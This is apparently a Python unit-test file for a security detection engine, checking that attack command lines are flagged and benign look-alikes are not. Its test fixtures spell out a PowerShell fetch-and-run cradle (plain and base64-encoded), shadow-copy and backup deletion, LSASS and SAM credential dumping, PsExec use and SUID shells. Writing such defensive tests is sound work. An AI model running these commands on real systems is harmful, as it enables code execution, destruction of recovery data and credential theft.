"""Content rules over detection rows (services/fusion/rules_detections.py, mapper SUID).

A rule NAME is not evidence; what the command does is. Each rule here has an attack
row that must be caught and a benign look-alike that must not be (or lands lower):

  MR-1  PowerShell that fetches and runs code, plain or base64/-EncodedCommand.
  MR-2  Commands that destroy recovery (shadow copies, backup catalogue, boot recovery).
  MR-4  A SUID shell or interpreter, in /usr/bin too.

Synthetic hosts, users and addresses only (TEST-NET, example names).
"""
import base64
import gzip
import os
import sys
import unittest

_HERE = os.path.dirname(os.path.abspath(__file__))
for _p in (_HERE, os.path.join(os.path.dirname(_HERE), "modules/backend")):
    if _p not in sys.path:
        sys.path.insert(0, _p)

import _optional_deps  # noqa: F401,E402
from _engine import D as R  # noqa: E402
from services.fusion import correlate  # noqa: E402
from services.fusion.mappers import map_agentic  # noqa: E402

HAY = "Windows.Hayabusa.Rules"
PSR = "DetectRaptor.Windows.Detection.Powershell.PSReadline"
SUID = "Linux.Sys.SUID"


def enc(script):
    return base64.b64encode(script.encode("utf-16le")).decode()


def hay(title, cmd, *, host="WS01", ts="2026-03-02T10:00:00Z", level="medium", parent=""):
    det = f"Cmdline: {cmd} ¦ Proc: C:\\Windows\\System32\\cmd.exe ¦ User: LAB\\alice"
    if parent:
        det += f" ¦ ParentCmdline: {parent}"
    return {"Title": title, "Level": level, "Channel": "Sec", "EID": 4688, "Computer": host,
            "Timestamp": ts, "Details": det, "_hostname": host, "_client_id": f"C.{host}"}


def fuse(data, floor="medium"):
    ents, rels = map_agentic(data, run_id="r1")
    g = correlate.assemble("c", [(ents, rels)], ["r1"], min_severity=floor)
    return [f for f in g.findings if f.kind != "cross_host"]


def titled(fs, text):
    return [f for f in fs if text in f.title]


CRADLE = "IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.7/a.ps1')"
PS = "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"


class DownloadExecute(unittest.TestCase):
    def test_encoded_cradle_is_high_and_says_it_decodes(self):
        fs = fuse({HAY: [hay("Suspicious Encoded PowerShell", f"{PS} -nop -w hidden -enc {enc(CRADLE)}")]})
        hit = titled(fs, "PowerShell decodes to download-and-execute")
        self.assertEqual(len(hit), 1, [f.title for f in fs])
        self.assertEqual(hit[0].severity, "high")
        self.assertIn("T1027", hit[0].mitre)
        self.assertIn("DownloadString", hit[0].summary)

    def test_monitoring_agent_encoded_command_is_not_a_cradle(self):
        benign = "[Console]::OutputEncoding=[Text.Encoding]::UTF8; Get-Service | ConvertTo-Json"
        fs = fuse({HAY: [hay("Suspicious Encoded PowerShell", f"{PS} -NoProfile -EncodedCommand {enc(benign)}")]})
        self.assertEqual(titled(fs, "download-and-execute"), [])

    def test_nested_encoding_and_iex_outside_the_blob(self):
        inner = f"{PS} -e {enc(CRADLE)}"
        fs = fuse({HAY: [hay("Encoded PowerShell", f"{PS} -ec {enc(inner)}", host="WS02")]})
        self.assertEqual(len(titled(fs, "decodes to download-and-execute")), 1)
        b64 = base64.b64encode(b"(New-Object Net.WebClient).DownloadString('http://203.0.113.9/x')").decode()
        cmd = f"{PS} -c \"iex ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('{b64}')))\""
        fs = fuse({HAY: [hay("Base64 In Command Line", cmd, host="WS03")]})
        self.assertEqual(len(titled(fs, "decodes to download-and-execute")), 1, [f.title for f in fs])

    def test_a_row_already_shown_is_raised_in_place_not_repeated(self):
        cmd = f"{PS} -enc {enc(CRADLE)}"
        fs = fuse({HAY: [hay("PowerShell Base64 Encoded IEX Cmdlet", cmd, level="high")]})
        hit = titled(fs, "download-and-execute")
        self.assertEqual(len(hit), 1, [f.title for f in fs])
        self.assertIn("SIGMA: PowerShell Base64 Encoded IEX Cmdlet", hit[0].title)

    def test_parent_command_line_does_not_make_the_child_a_cradle(self):
        fs = fuse({HAY: [hay("Whoami Execution", "whoami /priv", parent=f"{PS} -enc {enc(CRADLE)}")]})
        self.assertEqual(titled(fs, "download-and-execute"), [])

    def test_history_line_plain_cradle_vs_installer_download(self):
        def row(line, n):
            return {"Line": line, "LineNum": n, "Username": "alice", "RuleName": "T1059.001-PowerShell Web Request",
                    "FileInfo": {"Mtime": "2026-03-02T11:00:00Z"}, "_hostname": "WS04", "_client_id": "C.WS04"}
        fs = fuse({PSR: [row(CRADLE, 1)]})
        hit = titled(fs, "PowerShell download-and-execute")
        self.assertTrue(hit and all(f.severity == "high" for f in hit), [(f.title, f.severity) for f in fs])
        self.assertNotIn("decodes", hit[0].title)
        fs = fuse({PSR: [row("Invoke-WebRequest https://downloads.example.com/agent.msi -OutFile agent.msi", 2)]})
        self.assertEqual(titled(fs, "download-and-execute"), [])

    def test_far_apart_words_in_a_long_script_are_not_a_cradle(self):
        script = "Invoke-Expression $cfg\n" + ("# padding line\n" * 60) + "$wc = New-Object Net.WebClient"
        fs = fuse({HAY: [hay("Suspicious PowerShell", f"{PS} -enc {enc(script)}")]})
        self.assertEqual(titled(fs, "download-and-execute"), [])

    def test_fleet_routine_is_medium_a_one_day_push_stays_high(self):
        hosts = [f"PC{i:02d}" for i in range(12)]
        cmd = f"{PS} -enc {enc(CRADLE)}"
        filler = [hay("Other Rule", "notepad.exe", host=h) for h in hosts]
        routine = [hay("Encoded PowerShell", cmd, host=h, ts=f"2026-03-0{d}T09:00:00Z")
                   for h in hosts[:8] for d in (2, 4, 6)]
        fs = titled(fuse({HAY: filler + routine}), "download-and-execute")
        self.assertTrue(fs and all(f.severity == "medium" for f in fs), [(f.title, f.severity) for f in fs])
        push = [hay("Encoded PowerShell", cmd, host=h) for h in hosts[:8]]
        fs = titled(fuse({HAY: filler + push}), "download-and-execute")
        self.assertTrue(fs and all(f.severity == "high" for f in fs))

    def test_compressed_blob_is_capped(self):
        bomb = base64.b64encode(gzip.compress(b"A" * (20 * 1024 * 1024))).decode()
        out, _ = R._rule_text(f"iex (New-Object IO.Compression.GzipStream ... FromBase64String('{bomb}'))")[1]
        self.assertLess(len(out), 200 * 1024)


class RecoveryInhibition(unittest.TestCase):
    def test_shadow_delete_is_high(self):
        fs = fuse({HAY: [hay("Shadow Copies Deletion", "vssadmin.exe delete shadows /all /quiet")]})
        hit = titled(fs, "Recovery-inhibiting command")
        self.assertEqual([f.severity for f in hit], ["high"], [f.title for f in fs])
        self.assertIn("T1490", hit[0].mitre)

    def test_two_acts_from_two_records_within_an_hour_is_critical(self):
        fs = fuse({HAY: [hay("Shadow Copies Deletion", "vssadmin delete shadows /all /quiet"),
                         hay("Boot Configuration Tampering", "bcdedit /set {default} recoveryenabled No",
                             ts="2026-03-02T10:20:00Z")]})
        self.assertIn("critical", [f.severity for f in titled(fs, "Recovery-inhibiting command")])

    def test_one_command_line_naming_both_is_one_signal(self):
        cmd = "cmd /c vssadmin delete shadows /all /quiet & bcdedit /set {default} recoveryenabled no"
        fs = fuse({HAY: [hay("Shadow Copies Deletion", cmd)]})
        self.assertEqual([f.severity for f in titled(fs, "Recovery-inhibiting command")], ["high"])

    def test_two_acts_hours_apart_are_not_critical(self):
        fs = fuse({HAY: [hay("Shadow Copies Deletion", "vssadmin delete shadows /all /quiet"),
                         hay("Backup Catalog Deleted", "wbadmin delete catalog -quiet", ts="2026-03-02T14:00:00Z")]})
        sevs = [f.severity for f in titled(fs, "Recovery-inhibiting command")]
        self.assertEqual(sorted(sevs), ["high", "high"])

    def test_backup_housekeeping_is_not_raised(self):
        rows = [hay("Shadow Copy Activity", c, ts=f"2026-03-02T1{i}:00:00Z") for i, c in enumerate((
            "vssadmin create shadow /for=C:",
            "vssadmin list shadows",
            "vssadmin resize shadowstorage /for=C: /on=C: /maxsize=10%",
            "vssadmin resize shadowstorage /for=C: /on=C: /maxsize=UNBOUNDED",
            "wbadmin start backup -backupTarget:E: -include:C: -quiet"))]
        self.assertEqual(titled(fuse({HAY: rows}), "Recovery-inhibiting"), [])
        fs = fuse({HAY: [hay("Shadow Copies Deletion", "vssadmin delete shadows /for=C: /oldest /quiet")]})
        self.assertEqual([f.severity for f in titled(fs, "Recovery-inhibiting")], ["medium"])

    def test_tiny_shadow_storage_and_encoded_delete_are_high(self):
        fs = fuse({HAY: [hay("Shadow Storage Resize", "vssadmin resize shadowstorage /for=C: /on=C: /maxsize=401MB")]})
        self.assertEqual([f.severity for f in titled(fs, "Recovery-inhibiting")], ["high"])
        fs = fuse({HAY: [hay("Encoded PowerShell", f"{PS} -enc {enc('vssadmin delete shadows /all /quiet')}",
                             host="WS09")]})
        self.assertEqual([f.severity for f in titled(fs, "Recovery-inhibiting")], ["high"])


class Batch6(unittest.TestCase):
    """2026-12-15 review findings in the content rules (batch 6, items 6, 7, 10, 13)."""

    def test_two_rules_on_one_record_are_one_act(self):                 # item 6
        cmd = "cmd /c vssadmin delete shadows /all /quiet & wbadmin delete catalog -quiet"
        rows = [hay("Shadow Copies Deletion", cmd), hay("Backup Catalog Deleted", cmd)]
        for r in rows:
            r["RecordID"] = 77
        self.assertEqual([f.severity for f in titled(fuse({HAY: rows}), "Recovery-inhibiting")], ["high"])

    def test_a_wmi_delete_of_every_copy_is_not_selective(self):         # item 6
        for cmd, want in (('wmic shadowcopy where "ID is not null" delete', "high"),
                          ("wmic shadowcopy where \"ID='{0a1b2c3d-1111-2222-3333-444455556666}'\" delete", "medium"),
                          ("Get-WmiObject Win32_ShadowCopy | Where-Object {$_.ID -eq '{0a1b2c3d-1111}'} | "
                           "Remove-WmiObject", "medium")):
            self.assertEqual([f.severity for f in titled(fuse({HAY: [hay("Shadow Copies Deletion", cmd)]}),
                                                         "Recovery-inhibiting")], [want], cmd)
        # every copy deleted one by one within the hour is every copy (event-log rows, one per record)
        rows = [{"EventTime": f"2026-03-02T10:0{i}:00Z", "Computer": "WS01", "Channel": "Security",
                 "EventID": 4688, "Detection": {"Name": "T1490-Delete Volume Shadow Copies"},
                 "EventData": {"CommandLine": f"vssadmin delete shadows /shadow={{0a1b2c3d-{i}{i}{i}{i}}} /quiet"},
                 "_hostname": "WS01", "_client_id": "C.WS01"} for i in range(3)]
        self.assertEqual([f.severity for f in titled(fuse({"DetectRaptor.Windows.Detection.Evtx": rows}),
                                                     "Recovery-inhibiting")], ["high"])
        self.assertEqual([f.severity for f in titled(fuse({"DetectRaptor.Windows.Detection.Evtx": rows[:2]}),
                                                     "Recovery-inhibiting")], ["medium"])

    def test_pairing_is_one_pass_and_still_pairs(self):                 # item 13
        def h(cmd, rec, minute):
            return {"EventTime": f"2026-03-02T{10 + minute // 60:02d}:{minute % 60:02d}:00Z", "Computer": "WS01", "Channel": "Security",
                    "EventID": 4688, "EventRecordID": rec, "Detection": {"Name": f"T1490-Recovery {cmd.split()[0]}"},
                    "EventData": {"CommandLine": cmd}, "_hostname": "WS01", "_client_id": "C.WS01"}

        def critical(rows):
            hits = titled(fuse({"DetectRaptor.Windows.Detection.Evtx": rows}), "Recovery-inhibiting")
            self.assertTrue(hits)
            return "critical" in [f.severity for f in hits]
        shadow, boot = "vssadmin delete shadows /all /quiet", "bcdedit /set {default} recoveryenabled no"
        same = [h(f"{shadow} & rem {i}", i, i % 50) for i in range(5000)]
        self.assertFalse(critical(same))                              # one kind never pairs
        self.assertTrue(critical(same + [h(boot, 9999, 30)]))
        self.assertFalse(critical([h(shadow, 1, 0), h(boot, 1, 0)]))      # one record
        self.assertFalse(critical([h(shadow, 1, 0), h(boot, 2, 90)]))     # over an hour apart

    def test_fetch_and_run_words_in_a_comment_or_string_are_text(self):  # item 7
        for script in ("Write-Output 'iex (iwr https://example.org/script)'",
                       "# example: iex (iwr https://example.org/script)\nGet-Date",
                       "<# iex (New-Object Net.WebClient).DownloadString('http://x') #>\nGet-Date"):
            fs = fuse({HAY: [hay("Suspicious PowerShell", f"{PS} -enc {enc(script)}")]})
            self.assertEqual([(f.title, f.severity) for f in titled(fs, "download-and-execute")],
                             [("PowerShell contains download-and-execute text on WS01", "medium")], script)
        # an apostrophe in a double-quoted string does not hide the real cradle after it
        script = 'Write-Host "Don\'t stop"; ' + CRADLE
        fs = fuse({HAY: [hay("Suspicious PowerShell", f"{PS} -enc {enc(script)}")]})
        self.assertEqual([f.severity for f in titled(fs, "decodes to download-and-execute")], ["high"])

    def test_credential_dumping_by_content(self):                       # item 10
        for cmd in (r"rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump 620 C:\Users\Public\l.dmp full",
                    r"rundll32 comsvcs.dll #24 620 C:\t\a.bin full",
                    r"procdump64.exe -accepteula -ma lsass.exe C:\t\l.dmp",
                    r"reg.exe save HKLM\SAM C:\Users\Public\s.hiv",
                    r'reg save "HKLM\SECURITY" sec.hiv',
                    r'ntdsutil.exe "ac i ntds" "ifm" "create full C:\t" q q'):
            # PID 620 is lsass on WS01: the MiniDump is an LSASS dump (batch 7 item 4)
            lsass = [{"Pid": 620, "Ppid": 500, "Name": "lsass.exe", "Exe": r"C:\Windows\System32\lsass.exe",
                      "CreateTime": "2026-03-01T08:00:00Z", "_hostname": "WS01", "_client_id": "C.WS01"}]
            fs = titled(fuse({HAY: [hay("Some Rule", cmd)], "Windows.System.Pslist": lsass}), "Credential dumping")
            self.assertEqual([f.severity for f in fs], ["high"], cmd)
            self.assertTrue(fs[0].mitre[0].startswith("T1003"))
        for cmd in (r"reg save HKLM\SOFTWARE\Vendor C:\t\v.hiv", "procdump -ma notepad.exe",
                    r"rundll32.exe C:\Windows\System32\comsvcs.dll,ServiceMain"):
            self.assertEqual(titled(fuse({HAY: [hay("Some Rule", cmd)]}), "Credential dumping"), [], cmd)
        # the same command on most hosts on several days: a product's routine, medium
        hosts = [f"PC{i:02d}" for i in range(12)]
        rows = [hay("Other Rule", "notepad.exe", host=h) for h in hosts]
        rows += [hay("Hive Backup", r"reg save HKLM\SYSTEM C:\backup\sys.hiv", host=h, ts=f"2026-03-0{d}T02:00:00Z")
                 for h in hosts[:8] for d in (2, 4, 6)]
        fs = titled(fuse({HAY: rows}), "Credential dumping")
        self.assertTrue(fs and all(f.severity == "medium" for f in fs))

    def test_a_detectraptor_only_attack_chain_is_a_burst(self):         # item 10
        def evtx(rule, minute, cmd):
            return {"EventTime": f"2026-03-01T10:{minute:02d}:00Z", "Computer": "WS40", "Channel": "Security",
                    "EventID": 4688, "Detection": {"Name": rule},
                    "EventData": {"NewProcessName": cmd.split(" ")[0], "CommandLine": cmd},
                    "Message": "A new process has been created.", "_hostname": "WS40", "_client_id": "C.WS40"}
        rows = [evtx("T1033-Whoami Execution", 0, r"C:\Windows\System32\whoami.exe /all"),
                evtx("T1087.002-Domain Group Discovery", 2, r'C:\Windows\System32\net.exe group "domain admins" /domain'),
                evtx("T1003.001-Lsass Dump", 5, r"C:\Windows\System32\rundll32.exe C:\Windows\System32\comsvcs.dll, "
                                                r"MiniDump 620 C:\Users\Public\l.dmp full"),
                evtx("T1003.002-Registry Hive Export", 7, r"C:\Windows\System32\reg.exe save HKLM\SAM C:\Users\Public\s.hiv"),
                evtx("T1569.002-PsExec Service Start", 11, r"C:\Users\Public\PsExec64.exe \\srv01 -s cmd.exe")]
        ents, rels = map_agentic({"DetectRaptor.Windows.Detection.Evtx": rows}, run_id="r1")
        g = correlate.assemble("c", [(ents, rels)], ["r1"], min_severity="medium",
                               window={"start": "2026-03-01T00:00:00Z", "end": "2026-03-02T00:00:00Z"})
        (burst,) = titled(g.findings, "Burst of 5 detections")
        self.assertEqual("high", burst.severity)
        # reg save SAM; the MiniDump of PID 620 is a process memory dump until 620 is shown to be lsass
        self.assertEqual(1, len(titled(g.findings, "Credential dumping")))
        self.assertEqual(1, len(titled(g.findings, "Process memory dump")))
        # three detections, one technique, credential dumping among them: still a burst
        g = correlate.assemble("c", [map_agentic({"DetectRaptor.Windows.Detection.Evtx": rows[1:4]}, run_id="r1")],
                               ["r1"], min_severity="medium",
                               window={"start": "2026-03-01T00:00:00Z", "end": "2026-03-02T00:00:00Z"})
        self.assertEqual(1, len(titled(g.findings, "Burst of 3 detections")))


class SuidShell(unittest.TestCase):
    def row(self, path, host="lnx01", day=2):
        return {"OSPath": path, "Mtime": f"2026-03-{day:02d}T10:00:00Z", "_hostname": host, "_client_id": f"C.{host}"}

    def test_suid_shell_in_usr_bin_is_high(self):
        fs = fuse({SUID: [self.row("/usr/bin/bash"), self.row("/usr/bin/python3.11", day=9)]})
        hit = titled(fs, "SUID shell or interpreter")
        self.assertEqual(len(hit), 2, [f.title for f in fs])
        self.assertTrue(all(f.severity == "high" and "T1548.001" in f.mitre for f in hit))

    def test_stock_suid_set_stays_quiet(self):
        fs = fuse({SUID: [self.row(p) for p in ("/usr/bin/sudo", "/usr/bin/passwd", "/usr/bin/su",
                                                "/usr/bin/mount", "/bin/ping", "/usr/bin/bashbug")]})
        self.assertEqual(titled(fs, "SUID"), [])


if __name__ == "__main__":
    unittest.main()
